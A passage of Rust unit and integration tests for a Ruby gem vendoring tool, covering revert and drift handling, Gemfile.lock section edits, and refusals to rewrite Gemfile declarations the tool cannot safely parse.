            assert!(!root.join(".socket/vendor").exists(), "{declaration}");
        }
    }

    /// Malformed / hand-stripped ledger records must degrade to a drift
    /// warning — never a partial splice. Each tamper is probed with a
    /// DRY-RUN revert (no writes), so one vendored fixture serves the whole
    /// matrix; the intact entry still reverts byte-exactly afterwards.
    #[tokio::test]
    async fn revert_tampered_ledger_records_drift_instead_of_partial_splice() {
        let (_tmp, root, installed, blobs, record) =
            fixture_318(SPIKE_GEMFILE_CHECKSUMS, SPIKE_LOCK_CHECKSUMS_BEFORE).await;
        let (r1, e1, _) =
            unwrap_done(run_vendor_318(&root, &blobs, &installed, &record, false).await);
        assert!(r1.success, "{:?}", r1.error);
        let entry = e1.unwrap();
        assert_eq!(entry.wiring.len(), 3, "gemfile + lock spec + checksum");
        let wired_gemfile = tokio::fs::read(root.join(GEMFILE)).await.unwrap();
        let wired_lock = tokio::fs::read(root.join(GEMFILE_LOCK)).await.unwrap();

        fn t_gemfile_new_none(e: &mut VendorEntry) {
            e.wiring[0].new = None;
        }
        fn t_gemfile_original_none(e: &mut VendorEntry) {
            e.wiring[0].original = None;
        }
        fn t_lock_original_not_array(e: &mut VendorEntry) {
            e.wiring[1].original = Some(Value::Bool(true));
        }
        fn t_lock_new_remote_tampered(e: &mut VendorEntry) {
            let arr = e.wiring[1].new.as_mut().unwrap().as_array_mut().unwrap();
            arr[1] = Value::String("  broken".to_string());
        }
        fn t_checksum_new_none(e: &mut VendorEntry) {
            e.wiring[2].new = None;
        }
        type Tamper = fn(&mut VendorEntry);
        let cases: [(&str, Tamper); 5] = [
            ("gemfile record without `new`", t_gemfile_new_none),
            (
                "rewritten gemfile record without `original`",
                t_gemfile_original_none,
            ),
            (
                "lock record with non-array `original`",
                t_lock_original_not_array,
            ),
            (
                "lock record whose `new` lost its remote line",
                t_lock_new_remote_tampered,
            ),
            ("checksum record without `new`", t_checksum_new_none),
        ];
        for (label, tamper) in cases {
            let mut tampered = entry.clone();
            tamper(&mut tampered);
            let outcome = revert_gem(&tampered, &root, true).await;
            assert!(outcome.success, "{label}: {:?}", outcome.error);
            let drift = outcome
                .warnings
                .iter()
                .filter(|w| w.code == "vendor_lock_entry_drifted")
                .count();
            assert_eq!(drift, 1, "{label}: {:?}", outcome.warnings);
            assert_eq!(
                tokio::fs::read(root.join(GEMFILE)).await.unwrap(),
                wired_gemfile,
                "{label}: dry run writes nothing"
            );
            assert_eq!(
                tokio::fs::read(root.join(GEMFILE_LOCK)).await.unwrap(),
                wired_lock,
                "{label}"
            );
            assert!(root.join(copy_rel_318()).exists(), "{label}");
        }

        // The intact entry still restores everything byte-exactly.
        let outcome = revert_gem(&entry, &root, false).await;
        assert!(outcome.success, "{:?}", outcome.error);
        assert!(
            !outcome
                .warnings
                .iter()
                .any(|w| w.code == "vendor_lock_entry_drifted"),
            "{:?}",
            outcome.warnings
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            SPIKE_LOCK_CHECKSUMS_BEFORE
        );
    }

    /// The lock lost the `!` dep pin: the spec record's precondition fails →
    /// that record drifts and the whole revert writes nothing (#988). Before,
    /// the checksum record and the Gemfile still restored, pairing a
    /// registry Gemfile line with a lock that keeps the PATH section.
    #[tokio::test]
    async fn revert_missing_dep_pin_leaves_both_files_alone() {
        let (_tmp, root, installed, blobs, record) =
            fixture_318(SPIKE_GEMFILE_CHECKSUMS, SPIKE_LOCK_CHECKSUMS_BEFORE).await;
        let (r1, e1, _) =
            unwrap_done(run_vendor_318(&root, &blobs, &installed, &record, false).await);
        assert!(r1.success, "{:?}", r1.error);
        let entry = e1.unwrap();
        let wired = tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
            .await
            .unwrap();
        let wired_gemfile = tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap();
        let no_pin = wired.replace("DEPENDENCIES\n  rack (= 3.1.8)!\n", "DEPENDENCIES\n");
        assert_ne!(no_pin, wired, "fixture edit must hit the pin");
        tokio::fs::write(root.join(GEMFILE_LOCK), &no_pin)
            .await
            .unwrap();

        let outcome = revert_gem(&entry, &root, false).await;
        assert!(outcome.success, "{:?}", outcome.error);
        let drift = outcome
            .warnings
            .iter()
            .filter(|w| w.code == "vendor_lock_entry_drifted")
            .count();
        assert_eq!(drift, 1, "{:?}", outcome.warnings);
        assert!(
            outcome.kept_artifact && root.join(copy_rel_318()).exists(),
            "the lock still holds the PATH section: the copy dir is kept"
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            no_pin,
            "the lock is left exactly as found"
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            wired_gemfile,
            "the Gemfile keeps its `path:` while the lock keeps its PATH section"
        );
    }

    /// The whole CHECKSUMS section is gone: a lock without one carries no
    /// checksum for the gem, which is a valid registry lock, so the checksum
    /// record has converged. The spec splice and Gemfile restore normally
    /// and the artifact goes (with an all-or-nothing revert, calling this
    /// drift would wedge the entry until the user re-added the section).
    #[tokio::test]
    async fn revert_checksums_section_gone_is_converged() {
        let (_tmp, root, installed, blobs, record) =
            fixture_318(SPIKE_GEMFILE_CHECKSUMS, SPIKE_LOCK_CHECKSUMS_BEFORE).await;
        let (r1, e1, _) =
            unwrap_done(run_vendor_318(&root, &blobs, &installed, &record, false).await);
        assert!(r1.success, "{:?}", r1.error);
        let entry = e1.unwrap();
        let wired = tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
            .await
            .unwrap();
        let no_section = wired.replace("CHECKSUMS\n  rack (3.1.8)\n\n", "");
        assert_ne!(no_section, wired, "fixture edit must drop the section");
        tokio::fs::write(root.join(GEMFILE_LOCK), &no_section)
            .await
            .unwrap();

        let outcome = revert_gem(&entry, &root, false).await;
        assert!(outcome.success, "{:?}", outcome.error);
        let drift = outcome
            .warnings
            .iter()
            .filter(|w| w.code == "vendor_lock_entry_drifted")
            .count();
        assert_eq!(drift, 0, "{:?}", outcome.warnings);
        assert!(!outcome.kept_artifact);
        assert!(!root.join(copy_rel_318()).exists());
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            SPIKE_LOCK_CHECKSUMS_BEFORE
                .replace(&format!("CHECKSUMS\n{SPIKE_RACK_SHA_LINE}\n\n"), ""),
            "spec block + dep entry restored; no CHECKSUMS resurrected"
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            SPIKE_GEMFILE_CHECKSUMS
        );
    }

    /// A hand-deleted managed block (the `Added` Gemfile record's written
    /// text is gone) is already in its reverted state — convergence, not
    /// drift (LIVENESS CONTRACT: an Added record with no original is
    /// reverted once absent) — so the lock restores and the artifact is
    /// removed without a drift-keep.
    #[tokio::test]
    async fn revert_added_block_gone_is_converged() {
        let (_tmp, root, installed, blobs, record) =
            fixture(GEMFILE_TRANSITIVE, LOCK_TRANSITIVE).await;
        let (r1, e1, _) = unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(r1.success, "{:?}", r1.error);
        let entry = e1.unwrap();
        tokio::fs::write(root.join(GEMFILE), GEMFILE_TRANSITIVE)
            .await
            .unwrap();

        let outcome = revert_gem(&entry, &root, false).await;
        assert!(outcome.success, "{:?}", outcome.error);
        assert!(outcome.warnings.is_empty(), "{:?}", outcome.warnings);
        assert!(!outcome.kept_artifact);
        assert!(!root.join(format!(".socket/vendor/gem/{UUID}")).exists());
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            GEMFILE_TRANSITIVE
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            LOCK_TRANSITIVE
        );
    }

    /// The CHECKSUM reader's FIFO twin of
    /// [`fifo_lock_fails_fast_instead_of_wedging`]: on a CHECKSUMS-vendored
    /// project the checksum record is restored FIRST (reverse order), so a
    /// FIFO planted as the lock must fail revert fast through
    /// `revert_lock_checksum_record`'s guarded reader.
    #[cfg(unix)]
    #[tokio::test]
    async fn fifo_lock_fails_revert_via_checksum_reader() {
        let (_tmp, root, installed, blobs, record) =
            fixture_318(SPIKE_GEMFILE_CHECKSUMS, SPIKE_LOCK_CHECKSUMS_BEFORE).await;
        let (r1, e1, _) =
            unwrap_done(run_vendor_318(&root, &blobs, &installed, &record, false).await);
        assert!(r1.success, "{:?}", r1.error);
        let entry = e1.unwrap();
        assert_eq!(
            entry.wiring[2].kind, LOCK_CHECKSUM_WIRING_KIND,
            "checksum record is last → restored first"
        );

        let lock_path = root.join(GEMFILE_LOCK);
        tokio::fs::remove_file(&lock_path).await.unwrap();
        mkfifo(&lock_path);

        let deadline = std::time::Duration::from_secs(5);
        let fut = revert_gem(&entry, &root, false);
        let Ok(outcome) = tokio::time::timeout(deadline, fut).await else {
            use std::os::unix::fs::OpenOptionsExt;
            let _ = std::fs::OpenOptions::new()
                .write(true)
                .custom_flags(libc::O_NONBLOCK)
                .open(&lock_path);
            panic!("the checksum revert reader must fail fast on a FIFO");
        };
        assert!(!outcome.success, "{outcome:?}");
        assert!(
            outcome
                .error
                .as_deref()
                .unwrap_or("")
                .contains("unreadable Gemfile.lock"),
            "{:?}",
            outcome.error
        );
        assert!(
            root.join(format!(".socket/vendor/gem/{UUID}")).exists(),
            "failed revert must not delete the artifacts"
        );
    }

    /// Reverting one of TWO vendored gems must walk past the other's PATH
    /// section to find its own; both reverts land the fixture pair
    /// byte-exactly with zero drift.
    #[tokio::test]
    async fn multi_gem_revert_walks_past_other_path_sections() {
        let (_tmp, root, installed_rack, blobs, record_rack) =
            fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let (installed_puma, record_puma) = add_puma_fixture(&installed_rack, &blobs).await;
        let (r_rack, e_rack, _) = unwrap_done(
            run_vendor_purl(PURL, &root, &blobs, &installed_rack, &record_rack, false).await,
        );
        assert!(r_rack.success, "{:?}", r_rack.error);
        let (r_puma, e_puma, _) = unwrap_done(
            run_vendor_purl(
                PURL_PUMA,
                &root,
                &blobs,
                &installed_puma,
                &record_puma,
                false,
            )
            .await,
        );
        assert!(r_puma.success, "{:?}", r_puma.error);

        // puma's PATH section sorts FIRST, so rack's revert must walk past it.
        let rack_out = revert_gem(&e_rack.unwrap(), &root, false).await;
        assert!(rack_out.success, "{:?}", rack_out.error);
        assert!(
            !rack_out
                .warnings
                .iter()
                .any(|w| w.code == "vendor_lock_entry_drifted"),
            "{:?}",
            rack_out.warnings
        );
        let puma_out = revert_gem(&e_puma.unwrap(), &root, false).await;
        assert!(puma_out.success, "{:?}", puma_out.error);
        assert!(
            !puma_out
                .warnings
                .iter()
                .any(|w| w.code == "vendor_lock_entry_drifted"),
            "{:?}",
            puma_out.warnings
        );

        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            GEMFILE_DIRECT
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            LOCK_DIRECT
        );
        assert!(!root.join(format!(".socket/vendor/gem/{UUID}")).exists());
        assert!(!root
            .join(format!(".socket/vendor/gem/{UUID_PUMA}"))
            .exists());
    }

    // ── edit_lock / grammar fail-closed units (coverage-gap) ──────────────

    /// A GEM section without a `specs:` stanza is not a lock this backend
    /// understands — fail closed.
    #[test]
    fn edit_lock_missing_specs_stanza_fails_closed() {
        let lock = LOCK_DIRECT.replace("  specs:\n", "");
        assert_ne!(lock, LOCK_DIRECT);
        let err = edit_lock(&lock, "rack", "3.2.6", &copy_rel())
            .err()
            .expect("a specs:-less GEM section must fail closed");
        assert!(err.contains("no specs: stanza"), "{err}");
    }

    /// Re-vendor guards: our previous PATH section must carry exactly the
    /// shape vendor wrote — a missing spec entry and a hand-edited extra
    /// line each fail closed instead of being rewired around.
    #[test]
    fn edit_lock_revendor_path_section_guards_fail_closed() {
        let tail = "\nGEM\n  remote: https://rubygems.org/\n  specs:\n    puma (6.4.2)\n\nPLATFORMS\n  ruby\n\nDEPENDENCIES\n  puma\n  rack (= 3.2.6)!\n\nBUNDLED WITH\n   2.5.22\n";

        let lost = format!(
            "PATH\n  remote: {rel}\n  specs:\n    other (1.0)\n{tail}",
            rel = copy_rel()
        );
        let err = edit_lock(&lost, "rack", "3.2.6", &copy_rel())
            .err()
            .expect("a PATH section without its spec entry must fail closed");
        assert!(err.contains("lost its"), "{err}");

        let edited = format!(
            "PATH\n  remote: {rel}\n  specs:\n    rack (3.2.6)\n  hand: edit\n{tail}",
            rel = copy_rel()
        );
        let err = edit_lock(&edited, "rack", "3.2.6", &copy_rel())
            .err()
            .expect("a hand-edited PATH section must fail closed");
        assert!(err.contains("not the shape vendor wrote"), "{err}");
    }

    /// A non-PATH leading section (a GIT source — a real-world lock shape)
    /// keeps the legacy insert-before-GEM fallback: our PATH section lands
    /// between the GIT section and GEM, everything else byte-preserved.
    #[test]
    fn edit_lock_git_leading_section_keeps_insert_before_gem() {
        let git =
            "GIT\n  remote: https://example.com/dep.git\n  revision: abc123\n  specs:\n    dep (1.0)\n\n";
        let lock = format!("{git}{LOCK_DIRECT}");
        let edit = edit_lock(&lock, "rack", "3.2.6", &copy_rel()).unwrap();
        assert_eq!(edit.text, format!("{git}{}", expected_lock_direct()));
    }

    /// Tail-grammar rejects: text after the closing paren (or deeper indent)
    /// makes an entry unparseable — these `None`s are what route malformed
    /// lines into the fail-closed "not parseable" refusals.
    #[test]
    fn spec_and_checksum_entry_tail_grammar_rejects() {
        assert_eq!(spec_entry("    rack (3.2.6)"), Some(("rack", "3.2.6")));
        assert_eq!(spec_entry("    rack (3.2.6)x"), None);
        assert_eq!(
            checksum_entry("  rack (3.1.8) sha256=abc"),
            Some(("rack", "3.1.8"))
        );
        assert_eq!(checksum_entry("  rack (3.2.6)x"), None);
        assert_eq!(checksum_entry("   deep (1)"), None);
    }

    /// The in-sync hot path must skip OTHER gems' CHECKSUMS entries: a
    /// rerun over the transitive fixture (puma's registry sha line present)
    /// is a no-op that records nothing and rewrites nothing.
    #[tokio::test]
    async fn checksums_rerun_hot_path_skips_foreign_entries() {
        let gemfile = "source \"https://rubygems.org\"\n\ngem \"puma\"\n";
        let puma_sha_line =
            "  puma (6.4.2) sha256=9c4f1f9d8f7c3a1b5e2d6c8a0b4f7e1d3c5a9b8e7f6d4c2a1b3e5d7c9f8a6b4c";
        let lock = format!(
            "GEM\n  remote: https://rubygems.org/\n  specs:\n    puma (6.4.2)\n      nio4r (~> 2.0)\n    rack (3.1.8)\n\nPLATFORMS\n  aarch64-linux\n  ruby\n\nDEPENDENCIES\n  puma\n\nCHECKSUMS\n{puma_sha_line}\n{SPIKE_RACK_SHA_LINE}\n\nBUNDLED WITH\n   2.7.2\n"
        );
        let (_tmp, root, installed, blobs, record) = fixture_318(gemfile, &lock).await;
        let (r1, e1, _) =
            unwrap_done(run_vendor_318(&root, &blobs, &installed, &record, false).await);
        assert!(r1.success, "{:?}", r1.error);
        assert!(e1.is_some());
        let gemfile1 = tokio::fs::read(root.join(GEMFILE)).await.unwrap();
        let lock1 = tokio::fs::read(root.join(GEMFILE_LOCK)).await.unwrap();

        let (r2, e2, _) =
            unwrap_done(run_vendor_318(&root, &blobs, &installed, &record, false).await);
        assert!(r2.success, "{:?}", r2.error);
        assert!(
            e2.is_none(),
            "puma's foreign sha line must not defeat the in-sync hot path"
        );
        assert_eq!(tokio::fs::read(root.join(GEMFILE)).await.unwrap(), gemfile1);
        assert_eq!(
            tokio::fs::read(root.join(GEMFILE_LOCK)).await.unwrap(),
            lock1
        );
    }

    /// #826: the vendored rewrite replaces the declaration's whole line, so
    /// a second `;`-joined statement on it must refuse rather than vanish;
    /// a bare trailing `;` is a complete declaration and still rewrites.
    #[test]
    fn plan_gemfile_edit_semicolon_statements() {
        let rel = copy_rel();
        for gemfile in [
            "gem \"rack\", \"~> 3.1\"; gem \"rainbow\", \"3.1.1\"\n",
            "gem \"rack\", require: false;gem \"rainbow\" # pair\n",
        ] {
            let err = plan_gemfile_edit(gemfile, "rack", "3.2.6", &rel)
                .err()
                .expect("a second statement on the line must refuse");
            assert!(err.contains("another statement"), "{gemfile:?}: {err}");
        }
        for (gemfile, want) in [
            (
                "gem \"rack\", \"~> 3.1\";\n",
                format!("gem \"rack\", \"3.2.6\", path: \"{rel}\""),
            ),
            (
                "gem \"rack\", \"~> 3.1\"; # web\n",
                format!("gem \"rack\", \"3.2.6\", path: \"{rel}\""),
            ),
            (
                "gem \"rack\", require: false;\n",
                format!("gem \"rack\", \"3.2.6\", path: \"{rel}\", require: false"),
            ),
        ] {
            match plan_gemfile_edit(gemfile, "rack", "3.2.6", &rel) {
                Ok(GemfilePlan::Rewrite { new_line, .. }) => {
                    assert_eq!(new_line, want, "{gemfile:?}")
                }
                Ok(_) => panic!("{gemfile:?}: expected an in-place rewrite"),
                Err(e) => panic!("{gemfile:?}: {e}"),
            }
        }
    }

    /// [`plan_gemfile_edit`]'s refusal grammar, leg by leg — a wrong Gemfile
    /// rewrite executes on every `bundle`, so each unsafe shape must name
    /// its refusal (and the `gemspec` keyword must NOT block the Append).
    #[test]
    fn plan_gemfile_edit_refusal_grammar() {
        let rel = copy_rel();

        // (`GemfilePlan` is deliberately Debug-less, so refusals are pulled
        // out via `.err()` rather than `unwrap_err`.)
        let err = plan_gemfile_edit(
            "gem \"rack\", \"~> 3.0\"\ngem \"rack\"\n",
            "rack",
            "3.2.6",
            &rel,
        )
        .err()
        .expect("duplicate declarations must refuse");
        assert!(err.contains("more than once"), "{err}");

        let err = plan_gemfile_edit("gem(\"rack\", \"~> 3.1\")\n", "rack", "3.2.6", &rel)
            .err()
            .expect("a parenthesized call must refuse");
        assert!(err.contains("parenthesized"), "{err}");

        let err = plan_gemfile_edit("gem \"rack\" if ENV[\"CI\"]\n", "rack", "3.2.6", &rel)
            .err()
            .expect("trailing non-option tokens must refuse");
        assert!(err.contains("unexpected tokens"), "{err}");

        let err = plan_gemfile_edit(
            "gem \"rack\", \"~> 3.1\" unless ENV[\"CI\"]\n",
            "rack",
            "3.2.6",
            &rel,
        )
        .err()
        .expect("a conditional declaration must refuse");
        assert!(err.contains("conditional"), "{err}");

        // #340: the shared tail guard also catches continuations and
        // modifiers the old substring checks missed.
        for (gemfile, want) in [
            ("gem \"rack\", platforms: [\n  :mri]\n", "continues"),
            ("gem \"rack\", :require =>\n  false\n", "continues"),
            (
                "gem \"rack\", \"~> 3.1\"\tunless ENV[\"CI\"]\n",
                "conditional",
            ),
            ("gem \"rack\", require: false rescue nil\n", "rescue"),
            ("gem \"rack\", \"~> 3.1\" if::FEATURE\n", "conditional"),
            ("gem \"rack\", \"~> 3.1\" unless::FEATURE\n", "conditional"),
            (
                "gem \"rack\", \"~> 3.1\" if:enabled == ENV[\"MODE\"].to_sym\n",
                "conditional",
            ),
            (
                "gem \"rack\", require: <<~REQUIRE_PATH.chomp\n  rack\nREQUIRE_PATH\n",
                "continues",
            ),
            (
                "gem \"rack\", require: <<'REQUIRE_PATH'\nrack\nREQUIRE_PATH\n",
                "continues",
            ),
            (
                "gem \"rack\", require: \"#{<<~REQUIRE_PATH}\".chomp\n  rack\nREQUIRE_PATH\n",
                "continues",
            ),
        ] {
            let err = plan_gemfile_edit(gemfile, "rack", "3.2.6", &rel)
                .err()
                .expect("a multi-line or modified declaration must refuse");
            assert!(err.contains(want), "{gemfile:?}: {err}");
        }

        for gemfile in [
            "gem \"rack\", mypath: \"y\"\n",
            "gem \"rack\", path: File.expand_path(\"x\")\n",
        ] {
            let err = plan_gemfile_edit(gemfile, "rack", "3.2.6", &rel)
                .err()
                .expect("path-shaped options must refuse");
            assert!(err.contains("path:"), "{gemfile:?}: {err}");
        }

        // #652: every git source refuses, whatever its key or spelling —
        // bundler's built-in `gitlab:`, a custom `git_source(:local)`, and
        // the string-keyed `"git" =>` — since a vendored `path:` next to it
        // is a second source bundler refuses.
        for (gemfile, tok) in [
            ("gem \"rack\", gitlab: \"rack/rack\"\n", "`gitlab:`"),
            (
                "git_source(:local) { |r| \"/srv/#{r}\" }\ngem \"rack\", local: \"rack\"\n",
                "`local:`",
            ),
            ("gem \"rack\", \"git\" => \"/srv/rack\"\n", "`\"git\" =>`"),
        ] {
            let err = plan_gemfile_edit(gemfile, "rack", "3.2.6", &rel)
                .err()
                .unwrap_or_else(|| panic!("{gemfile:?}: a git source must refuse"));
            assert!(err.contains(tok), "{gemfile:?}: {err}");
        }

        for options in [
            "require: { if: \"rack\" }.values",
            "require: \"<<REQUIRE_PATH\"",
            "require: '#{<<REQUIRE_PATH}'",
            "require: \"\\#{<<REQUIRE_PATH}\"",
            "group: :unless",
        ] {
            let gemfile = format!("gem \"rack\", {options}\n");
            let plan = plan_gemfile_edit(&gemfile, "rack", "3.2.6", &rel).unwrap();
            let GemfilePlan::Rewrite { new_line, .. } = plan else {
                panic!("a one-line declaration must rewrite: {gemfile}");
            };
            assert!(new_line.ends_with(options), "{new_line}");
        }

        // `gemspec name: "rack"` opens with the keyword but continues as an
        // identifier — NOT a gem-call mention; the transitive Append stays
        // available (the identifier-continuation guard must not false-fire).
        let plan = plan_gemfile_edit(
            "source \"https://rubygems.org\"\n\ngemspec name: \"rack\"\n",
            "rack",
            "3.2.6",
            &rel,
        )
        .unwrap();
        assert!(matches!(plan, GemfilePlan::Append { .. }));
    }

    /// #2518: bundler takes a trailing Hash as the call's options, however
    /// it is written. The rewrite keeps `key: value` arguments and drops the
    /// rest as version requirements, so a `{ … }` literal or a name that
    /// holds the options would lose `require: false`, `group:` and
    /// `platforms:` while `vendor` reports success. Each is refused before
    /// any write, and the refusal names the spelling that works.
    #[tokio::test]
    async fn a_trailing_options_hash_is_refused_not_dropped() {
        for decl in [
            "gem \"rack\", \"~> 3.1\", { require: false }",
            "gem \"rack\", \"~> 3.1\", { :require => false }",
            "gem \"rack\", \"~> 3.1\", { \"require\" => false }",
            "gem \"rack\", \"~> 3.1\", { platforms: :jruby }",
            "gem \"rack\", \"~> 3.1\", { require: false } # web",
            "gem \"rack\", \"~> 3.1\", OPTS",
            "gem \"rack\", \"~> 3.1\", OPTS # web",
            "gem \"rack\", \"~> 3.1\", opts;",
            // A splat hides how many requirements precede the last argument.
            "gem \"rack\", *RV, OPTS",
        ] {
            for nl in ["\n", "\r\n"] {
                let gemfile = format!(
                    "source \"https://rubygems.org\"{nl}{nl}OPTS = {{ require: false, group: :web }}{nl}opts = OPTS{nl}RV = [\"~> 3.1\"]{nl}{decl}{nl}"
                );
                let (_tmp, root, installed, blobs, record) = fixture(&gemfile, LOCK_DIRECT).await;
                let (code, detail) =
                    unwrap_refused(run_vendor(&root, &blobs, &installed, &record, false).await);
                assert_eq!(code, "gemfile_declaration_not_editable", "{decl}");
                assert!(detail.contains("options"), "{decl}: {detail}");
                assert!(
                    detail.contains("`key: value` arguments"),
                    "{decl}: names the spelling that is kept: {detail}"
                );
                // Hosted mode refuses the same line, so it is not named.
                assert_names_other_modes(&detail, &["agent"]);
                assert!(!root.join(".socket").exists(), "{decl}");
                assert_eq!(
                    tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
                    gemfile,
                    "{decl}: the Gemfile is untouched"
                );
            }
        }

        // A hash as the only argument: the lock's entry has no requirement.
        let lock = LOCK_DIRECT.replace("  rack (~> 3.1)\n", "  rack\n");
        for decl in [
            "gem \"rack\", { require: false, group: :test }",
            "gem \"rack\", OPTS",
        ] {
            let gemfile =
                format!("source \"https://rubygems.org\"\n\nOPTS = {{ group: :test }}\n{decl}\n");
            let (_tmp, root, installed, blobs, record) = fixture(&gemfile, &lock).await;
            let (code, detail) =
                unwrap_refused(run_vendor(&root, &blobs, &installed, &record, false).await);
            assert_eq!(code, "gemfile_declaration_not_editable", "{decl}");
            assert!(detail.contains("options"), "{decl}: {detail}");
            assert!(!root.join(".socket").exists(), "{decl}");
        }
    }

    /// #2614: the options check reads the line the plan rewrites, whatever
    /// stands above it. Here that is Ruby that prints a message with an
    /// apostrophe (a `%( … )` string or a heredoc after a command call),
    /// and code the declaration reader cannot follow (an apostrophe as a
    /// character literal after a command call).
    #[tokio::test]
    async fn a_trailing_options_hash_below_a_message_is_refused_not_dropped() {
        for head in [
            "puts %(Don't run bundler as root)\n",
            "warn <<MSG\nDon't run bundler as root\nMSG\n",
            "abort %(Don't) if ENV[\"NOPE\"]\n",
            "puts ?' if ENV[\"QUOTE\"]\n",
        ] {
            for decl in [
                "gem \"rack\", \"~> 3.1\", { require: false }",
                "gem \"rack\", \"~> 3.1\", OPTS",
            ] {
                let gemfile = format!(
                    "source \"https://rubygems.org\"\n\nOPTS = {{ require: false, group: :web }}\n{head}{decl}\n"
                );
                let (_tmp, root, installed, blobs, record) = fixture(&gemfile, LOCK_DIRECT).await;
                let (code, detail) =
                    unwrap_refused(run_vendor(&root, &blobs, &installed, &record, false).await);
                assert_eq!(code, "gemfile_declaration_not_editable", "{head:?} {decl}");
                assert!(detail.contains("options"), "{head:?} {decl}: {detail}");
                assert!(!root.join(".socket").exists(), "{head:?} {decl}");
                assert_eq!(
                    tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
                    gemfile,
                    "{head:?} {decl}: the Gemfile is untouched"
                );
            }
        }
    }

    /// #2614: the line the plan rewrites is checked even when the
    /// declaration reader lists other calls for the gem and not that one.
    #[test]
    fn the_options_check_reads_the_line_the_plan_rewrites() {
        // The reader takes the character literal after a command call for
        // an open string, so it lists no call below it; the line is read
        // on its own.
        let head = "source \"https://rubygems.org\"\n\nputs ?' if ENV[\"QUOTE\"]\n";
        let hash = format!("{head}gem \"rack\", \"~> 3.1\", {{ require: false }}\n");
        assert!(declarations::declarations(&hash)
            .of("rack")
            .next()
            .is_none());
        let refusal = options_hash_refusal(&hash, LOCK_DIRECT, "rack", 3);
        assert!(
            refusal
                .as_deref()
                .is_some_and(|why| why.contains("is a hash")),
            "{refusal:?}"
        );
        // A line with no such argument is rewritten as before.
        let plain = format!("{head}gem \"rack\", \"~> 3.1\", require: false\n");
        assert_eq!(options_hash_refusal(&plain, LOCK_DIRECT, "rack", 3), None);
    }

    /// The options check reads every declaration the reader lists for the
    /// gem, not the first: the one the line grammar rewrites may come
    /// second (the first here shares its line with other code, so the line
    /// grammar does not take it).
    #[test]
    fn the_options_check_reads_every_declaration_of_the_gem() {
        let gemfile = "source \"https://rubygems.org\"\n\nx = 1; gem \"rack\", \"~> 3.1\" if false\ngem \"rack\", \"~> 3.1\", { require: false }\n";
        assert!(
            matches!(
                plan_gemfile_edit(gemfile, "rack", "3.2.6", &copy_rel()),
                Ok(GemfilePlan::Rewrite { line: 3, .. })
            ),
            "premise: the plan rewrites the second call"
        );
        let refusal = options_hash_refusal(gemfile, LOCK_DIRECT, "rack", 3);
        assert!(
            refusal
                .as_deref()
                .is_some_and(|why| why.contains("is a hash")),
            "{refusal:?}"
        );
    }

    /// A Gemfile that no longer holds the wired line has converged unless
    /// a line of CODE points the gem at a path or a source: the same line
    /// as text (#2582) declares nothing.
    #[test]
    fn a_path_line_that_is_text_does_not_keep_the_lock_wired() {
        let written = format!("gem \"rack\", \"3.2.6\", path: \"{}\"", copy_rel());
        let elsewhere = "gem \"rack\", path: \"../rack\"";
        let head = "source \"https://rubygems.org\"\n\ngem \"rack\", \"~> 3.1\"\n";
        for (what, twin) in [
            ("=begin block", format!("=begin\n{elsewhere}\n=end\n")),
            ("heredoc", format!("NOTE = <<TEXT\n{elsewhere}\nTEXT\n")),
            ("data section", format!("__END__\n{elsewhere}\n")),
        ] {
            assert!(
                matches!(
                    gemfile_left_without_our_line(&format!("{head}{twin}"), &written),
                    RecordRevert::Done
                ),
                "{what}"
            );
        }
        // The same line as code is drift.
        assert!(matches!(
            gemfile_left_without_our_line(
                &format!("source \"https://rubygems.org\"\n\n{elsewhere}\n"),
                &written
            ),
            RecordRevert::Drifted
        ));
    }

    /// #2518 (and #847): a last argument that is not a literal is still a
    /// version requirement, dropped for the exact pin, when the lock shows
    /// one requirement for each positional argument; and options written
    /// as `key: value` or `**opts` are kept, as before.
    #[tokio::test]
    async fn a_trailing_requirement_the_lock_shows_is_still_rewritten() {
        let rel = copy_rel();
        let two = LOCK_DIRECT.replace("  rack (~> 3.1)\n", "  rack (~> 3.1, >= 3.1.2)\n");
        for (decl, lock, want) in [
            (
                "gem \"rack\", RACK_VERSION",
                LOCK_DIRECT,
                format!("gem \"rack\", \"3.2.6\", path: \"{rel}\""),
            ),
            (
                "gem \"rack\", ENV.fetch(\"RACK\", \"~> 3.1\") # pinned",
                LOCK_DIRECT,
                format!("gem \"rack\", \"3.2.6\", path: \"{rel}\" # pinned"),
            ),
            (
                "gem \"rack\", \">= 3.1.2\", RACK_VERSION",
                two.as_str(),
                format!("gem \"rack\", \"3.2.6\", path: \"{rel}\""),
            ),
            (
                "gem \"rack\", RACK_VERSION, require: false",
                LOCK_DIRECT,
                format!("gem \"rack\", \"3.2.6\", path: \"{rel}\", require: false"),
            ),
            (
                "gem \"rack\", \"~> 3.1\", **OPTS",
                LOCK_DIRECT,
                format!("gem \"rack\", \"3.2.6\", path: \"{rel}\", **OPTS"),
            ),
            (
                "gem \"rack\", \"~> 3.1\", :require => false",
                LOCK_DIRECT,
                format!("gem \"rack\", \"3.2.6\", path: \"{rel}\", :require => false"),
            ),
        ] {
            let gemfile = format!(
                "source \"https://rubygems.org\"\n\nRACK_VERSION = \"~> 3.1\"\nOPTS = {{ require: false }}\n{decl}\n"
            );
            let (_tmp, root, installed, blobs, record) = fixture(&gemfile, lock).await;
            let (result, _entry, _w) =
                unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
            assert!(result.success, "{decl}: {:?}", result.error);
